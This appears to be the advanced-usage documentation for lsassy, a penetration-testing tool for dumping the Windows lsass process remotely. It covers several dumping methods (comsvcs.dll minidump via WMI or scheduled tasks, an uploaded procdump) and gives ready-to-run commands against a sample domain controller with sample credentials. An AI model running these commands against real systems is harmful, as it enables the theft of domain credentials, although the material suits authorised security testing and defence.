# Advanced Usage

Different lsass dumping methods are implemented in **lsassy**, and some option are provided to give control to the user on how the tool will proceed.

## Dumping methods

This tool can dump lsass in different ways.

Dumping methods (`-m` or `--method`)
* **0**: Try all methods (dll then procdump) to dump lsass, stop on success (Requires -p if dll method fails)
* **1**: comsvcs.dll method, stop on success (default)
* **2**: Procdump method, stop on success (Requires -p)
* **3**: comsvcs.dll + Powershell method, stop on success
* **4**: comsvcs.dll + cmd.exe method

### comsvcs.dll method

This method **only uses built-in Windows files** to extract remote credentials. It uses **minidump** function from **comsvcs.dll** to dump **lsass** process.

This method can only be used when context has **SeDebugPrivilege**. This privilege is either in Powershell local admin context, or cmd.exe SYSTEM context.

Two execution methods can be used.
1. **WMIExec** with cmd.exe (no SeDebugPrivilege), or powershell (SeDebugPrivilege)
2. **ScheduledTasks** with SYSTEM context (SeDebugPrivilege)

### Procdump method

This method uploads **procdump.exe** from SysInternals to dump **lsass** process. It will first try to execute
procdump using WMI, and if it fails it will create a remote task, execute it and delete it.

#### Examples

```bash
lsassy adsec.local/jsnow:Winter_is_coming@dc01.adsec.local -m 0 -p /opt/Sysinternals/procsdump.exe
lsassy adsec.local/jsnow:Winter_is_coming@dc01.adsec.local -m 1
lsassy adsec.local/jsnow:Winter_is_coming@dc01.adsec.local -m 2 -p /opt/Sysinternals/procsdump.exe
lsassy adsec.local/jsnow:Winter_is_coming@dc01.adsec.local -m 3
lsassy adsec.local/jsnow:Winter_is_coming@dc01.adsec.local -m 4
```

## Remote parsing only

lsassy can parse an already dumped lsass process.

```
lsassy [--hashes [LM:]NT] --dumppath share/path/to/dump.dmp [<domain>/]<user>[:<password>]@<target>
```

### Example

Analyse remote dump located in `C:\Windows\Temp\lsass.dmp`
```
lsassy --dumppath c$/Windows/Temp/lsass.dmp adsec.local/jsnow:Winter_is_coming@dc01.adsec.local
```

## Timeout

It happens that targets are slow systems that take a while to dump lsass. If that happens, you can use the `--timeout` flag that will tell **lsassy** to wait `n` seconds before considering that the dump failed.

```
lsassy [--hashes [LM:]NT] --timeout <N (seconds)> [<domain>/]<user>[:<password>]@<target>
```

### Example

Wait for 30s before considering that the dump failed.
```
lsassy --timeout 30 adsec.local/jsnow:Winter_is_coming@dc01.adsec.local
```